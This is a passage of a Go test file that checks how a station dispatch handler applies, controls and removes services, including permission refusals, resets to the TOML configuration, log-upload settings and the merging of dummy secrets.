	existing := &model.Task{Name: "station-heartbeat", Kind: model.KindService, ExecutionDef: &model.ShellExecution{Script: "heartbeat.sh"}, StationTaskID: "heartbeat"}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"station-heartbeat": existing})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceRemove(protocol.ServiceRemove{TaskID: "heartbeat"})
	require.NoError(t, err)
	assert.Equal(t, []string{"station-heartbeat"}, runner.removed)
}

// Regression: service:apply registers a station-declared service under its
// sanitized name, not the bare taskId; remove has to find it there.
func TestHandleServiceRemove_DropsAppliedService(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	runner := h.taskManager.(*fakeTaskRunner)
	require.NoError(t, h.HandleServiceApply(protocol.ServiceApply{LogUpload: protocol.LogUploadNone, TaskID: "01JSVC", Spec: shellScript(t, "serve"),
		Settings: &protocol.ServiceSettings{Instances: 1},
		State:    protocol.DesiredStateStopped}))

	require.NoError(t, h.HandleServiceRemove(protocol.ServiceRemove{TaskID: "01JSVC"}))
	assert.Equal(t, []string{"station-01JSVC"}, runner.removed)
}

// Regression: a TOML-defined [services.*] entry resolves through the same
// bare-name lookup as a station-declared service (both are Kind == KindService
// in the same registry), so resolveServiceTarget alone can't tell them apart.
// service:remove must refuse to delete one anyway, or a control-plane peer
// could desync the running task set from runwisp.toml with no reload path
// back (the reconciler's diff baseline still has it, so a reload won't
// restore it).
func TestHandleServiceRemove_RejectsTOMLDefinedService(t *testing.T) {
	existing := &model.Task{Name: "heartbeat", Kind: model.KindService, ExecutionDef: &model.ShellExecution{Script: "heartbeat.sh"}}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"heartbeat": existing})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceRemove(protocol.ServiceRemove{TaskName: "heartbeat"})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeForbidden, ce.Code)
	assert.Empty(t, runner.removed, "a TOML-defined service must never be removed by the control plane")
}

// service:remove must refuse to delete a non-service TOML task even if its name
// is supplied.
func TestHandleServiceRemove_RejectsNonServiceTask(t *testing.T) {
	cron := &model.Task{Name: "backup", Kind: model.KindTask, ExecutionDef: &model.ShellExecution{Script: "backup.sh"}}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"backup": cron})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceRemove(protocol.ServiceRemove{TaskName: "backup"})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeConflict, ce.Code)
	assert.Empty(t, runner.removed, "a non-service task must never be removed")
}

// A remove for a service that isn't registered is a no-op: the desired end state
// (service gone) already holds, so it must not error.
func TestHandleServiceRemove_UnknownTaskIsNoop(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceRemove(protocol.ServiceRemove{TaskID: "01JMISSING0000000000000000"})
	require.NoError(t, err)
	assert.Empty(t, runner.removed)
}

// A manual_trigger = false service is locked to its TOML definition: the
// control plane may not rescale or retune it through service:apply, just as
// service:control refuses it.
func TestHandleServiceApply_MergeRejectedWhenManualTriggerDisabled(t *testing.T) {
	existing := &model.Task{
		Name:          "locked",
		Kind:          model.KindService,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
		ManualTrigger: false,
		ExecutionDef:  &model.ShellExecution{Script: "run.sh"},
	}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"locked": existing})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "locked",
		Settings:  &protocol.ServiceSettings{Instances: 5, RestartDelayMs: new(1)},
		State:     protocol.DesiredStateStopped,
	})
	var stErr *StationError
	require.ErrorAs(t, err, &stErr)
	assert.Equal(t, protocol.ErrorCodeForbidden, stErr.Code)
	assert.Empty(t, runner.upserted)
	assert.Equal(t, 1, existing.Instances)
}

// HandleServiceControl resolves a TOML service by its taskName and a
// station-declared service by its taskId (→ station-<id>), so both reach the
// supervisor.
func TestHandleServiceControl_ResolvesBareNameAndStationID(t *testing.T) {

	t.Run("taskName of a TOML service", func(t *testing.T) {
		existing := &model.Task{Name: "heartbeat", Kind: model.KindService, ManualTrigger: true}
		h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"heartbeat": existing})
		runner := h.taskManager.(*fakeTaskRunner)
		err := h.HandleServiceControl(protocol.ServiceControl{TaskName: "heartbeat", Action: protocol.ServiceActionStart})
		require.NoError(t, err)
		assert.Equal(t, []string{"heartbeat"}, runner.startedServices)
	})

	t.Run("taskId of a station-declared service", func(t *testing.T) {
		h := newDispatchHandler(shellAvailable(), nil)
		runner := h.taskManager.(*fakeTaskRunner)
		err := h.HandleServiceControl(protocol.ServiceControl{TaskID: "svc-1", Action: protocol.ServiceActionStart})
		require.NoError(t, err)
		assert.Equal(t, []string{"station-svc-1"}, runner.startedServices)
	})
}

// Each apply starts from the TOML definition, so an override the station
// stops sending (reset) gives the TOML's command and env back.
func TestHandleServiceApply_MergeResetsToTOML(t *testing.T) {
	toml := &model.Task{
		Name:          "heartbeat",
		Kind:          model.KindService,
		ManualTrigger: true,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
		Env:           map[string]string{"A": "1"},
		ExecutionDef:  &model.ShellExecution{Script: "heartbeat.sh"},
	}
	live := *toml
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"heartbeat": &live})
	h.localTasks = runtime.NewTaskRegistry(map[string]*model.Task{"heartbeat": toml})
	runner := h.taskManager.(*fakeTaskRunner)

	require.NoError(t, h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "heartbeat", Spec: shellScript(t, "override.sh"),
		Settings: &protocol.ServiceSettings{Instances: 2},
		State:    protocol.DesiredStateStopped,
	}))
	require.NoError(t, h.HandleServiceApply(protocol.ServiceApply{LogUpload: protocol.LogUploadNone, TaskName: "heartbeat", State: protocol.DesiredStateStopped}))
	require.Len(t, runner.upserted, 2)
	got := runner.upserted[1]
	assert.Same(t, toml.ExecutionDef, got.ExecutionDef)
	assert.Equal(t, 1, got.Instances)
	assert.Equal(t, map[string]string{"A": "1"}, got.Env)
}

// restartPolicy sets when the instances restart; absent keeps the TOML's
// (always for a station-declared service).
func TestHandleServiceApply_RestartPolicy(t *testing.T) {
	toml := &model.Task{Name: "web", Kind: model.KindService, ManualTrigger: true, Restart: model.RestartOnFailure, Instances: 1, ExecutionDef: &model.ShellExecution{Script: "serve"}}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"web": toml})
	h.localTasks = runtime.NewTaskRegistry(map[string]*model.Task{"web": toml})
	runner := h.taskManager.(*fakeTaskRunner)
	apply := func(svc protocol.ServiceApply) model.RestartPolicy {
		t.Helper()
		svc.LogUpload, svc.State, svc.Settings = protocol.LogUploadNone, protocol.DesiredStateStopped, &protocol.ServiceSettings{}
		require.NoError(t, h.HandleServiceApply(svc))
		return runner.upserted[len(runner.upserted)-1].Restart
	}

	assert.Equal(t, model.RestartNever, apply(protocol.ServiceApply{TaskName: "web", RestartPolicy: protocol.RestartPolicyNever}))
	assert.Equal(t, model.RestartOnFailure, apply(protocol.ServiceApply{TaskName: "web"}), "absent goes back to the TOML's")
	declared := protocol.ServiceApply{TaskID: "svc-1", Spec: shellScript(t, "serve")}
	assert.Equal(t, model.RestartAlways, apply(declared))
	declared.RestartPolicy = protocol.RestartPolicyOnFailure
	assert.Equal(t, model.RestartOnFailure, apply(declared))
}

func TestHandleServiceApply_RejectsUnknownEnums(t *testing.T) {
	h := newDispatchHandler(executor.Availability{Shell: executor.BackendStatus{Available: true}}, nil)
	for name, svc := range map[string]protocol.ServiceApply{
		"backoff": {Settings: &protocol.ServiceSettings{RestartBackoff: "fibonacci"}, State: protocol.DesiredStateRunning},
		"restart": {RestartPolicy: "sometimes", State: protocol.DesiredStateRunning},
		"state":   {State: "paused"},
	} {
		svc.TaskID, svc.Spec, svc.LogUpload = "01HZX5Z8Q8YB6T2W6Z8Q8YB6T2", shellScript(t, "serve"), protocol.LogUploadNone
		se, ok := errors.AsType[*StationError](h.HandleServiceApply(svc))
		require.True(t, ok, name)
		assert.Equal(t, protocol.ErrorCodeUnsupported, se.Code, name)
	}
}

// A service message names its service by exactly one of taskId and taskName,
// and neither can reach a task of the other kind.
func TestServiceTarget(t *testing.T) {
	toml := &model.Task{Name: "web", Kind: model.KindService, ManualTrigger: true}
	squatter := &model.Task{Name: "station-01J", Kind: model.KindService, ManualTrigger: true}
	declared := &model.Task{Name: "station-01K", Kind: model.KindService, ManualTrigger: true, StationTaskID: "01K"}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"web": toml, squatter.Name: squatter, declared.Name: declared})

	for name, c := range map[string]struct {
		id, local string
		code      protocol.ErrorCode
	}{
		"neither":                       {code: protocol.ErrorCodeInvalid},
		"both":                          {id: "01K", local: "web", code: protocol.ErrorCodeInvalid},
		"unknown taskName":              {local: "api", code: protocol.ErrorCodeNotFound},
		"taskName of a declared one":    {local: "station-01K", code: protocol.ErrorCodeNotFound},
		"taskId over a local station-*": {id: "01J", code: protocol.ErrorCodeConflict},
	} {
		err := h.HandleServiceControl(protocol.ServiceControl{TaskID: c.id, TaskName: c.local, Action: protocol.ServiceActionStart})
		se, ok := errors.AsType[*StationError](err)
		require.True(t, ok, name)
		assert.Equal(t, c.code, se.Code, name)
	}
	require.NoError(t, h.HandleServiceControl(protocol.ServiceControl{TaskID: "01K", Action: protocol.ServiceActionStart}))
	require.NoError(t, h.HandleServiceControl(protocol.ServiceControl{TaskName: "web", Action: protocol.ServiceActionStart}))
}

// logUpload is required on every apply, is refused when unknown, and is what
// the service's runs will follow until the next apply.
func TestHandleServiceApply_LogUpload(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	runner := h.taskManager.(*fakeTaskRunner)
	svc := protocol.ServiceApply{TaskID: "svc-1", Spec: shellScript(t, "serve"), State: protocol.DesiredStateRunning}

	se, ok := errors.AsType[*StationError](h.HandleServiceApply(svc))
	require.True(t, ok)
	assert.Equal(t, protocol.ErrorCodeInvalid, se.Code)

	svc.LogUpload = "sometimes"
	se, ok = errors.AsType[*StationError](h.HandleServiceApply(svc))
	require.True(t, ok)
	assert.Equal(t, protocol.ErrorCodeUnsupported, se.Code)
	assert.Empty(t, runner.upserted)

	svc.LogUpload = protocol.LogUploadNone
	require.NoError(t, h.HandleServiceApply(svc))
	name := runner.upserted[0].Name
	assert.Equal(t, protocol.LogUploadNone, h.serviceLogUploadFor(name))

	svc.LogUpload = protocol.LogUploadArchive
	require.NoError(t, h.HandleServiceApply(svc))
	assert.Equal(t, protocol.LogUploadArchive, h.serviceLogUploadFor(name))

	require.NoError(t, h.HandleServiceRemove(protocol.ServiceRemove{TaskID: "svc-1"}))
	assert.Equal(t, protocol.LogUploadNone, h.serviceLogUploadFor(name), "a removed service's last run uploads nothing")
}

// service:apply's secrets merge over a TOML service's own (the station's
// value wins), behind the same station-dispatch gate as an env override.
func TestHandleServiceApply_MergeSecrets(t *testing.T) {
	service := func() *model.Task {
		return &model.Task{
			Name: "web", Kind: model.KindService, ManualTrigger: true, Restart: model.RestartAlways,
			Instances: 1, MaxConcurrent: 1, Run: "node server.js",
			Secrets: map[string]string{"DB_PASS": "toml", "KEEP": "k"},
		}
	}
	apply := protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "web",
		Spec:      json.RawMessage("null"),
		Options:   &protocol.RunOptions{Secrets: map[string]string{"DB_PASS": "station"}},
		State:     protocol.DesiredStateStopped,
	}

	gated := newDispatchHandler(executor.Availability{Shell: executor.BackendStatus{Reason: "station dispatch disabled", Policy: true}}, map[string]*model.Task{"web": service()})
	var ce *StationError
	require.ErrorAs(t, gated.HandleServiceApply(apply), &ce)
	assert.Equal(t, protocol.ErrorCodeForbidden, ce.Code)
	assert.Empty(t, gated.taskManager.(*fakeTaskRunner).upserted)

	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"web": service()})
	require.NoError(t, h.HandleServiceApply(apply))
	upserted := h.taskManager.(*fakeTaskRunner).upserted
	require.Len(t, upserted, 1)
	assert.Equal(t, map[string]string{"DB_PASS": "station", "KEEP": "k"}, upserted[0].Secrets)
}
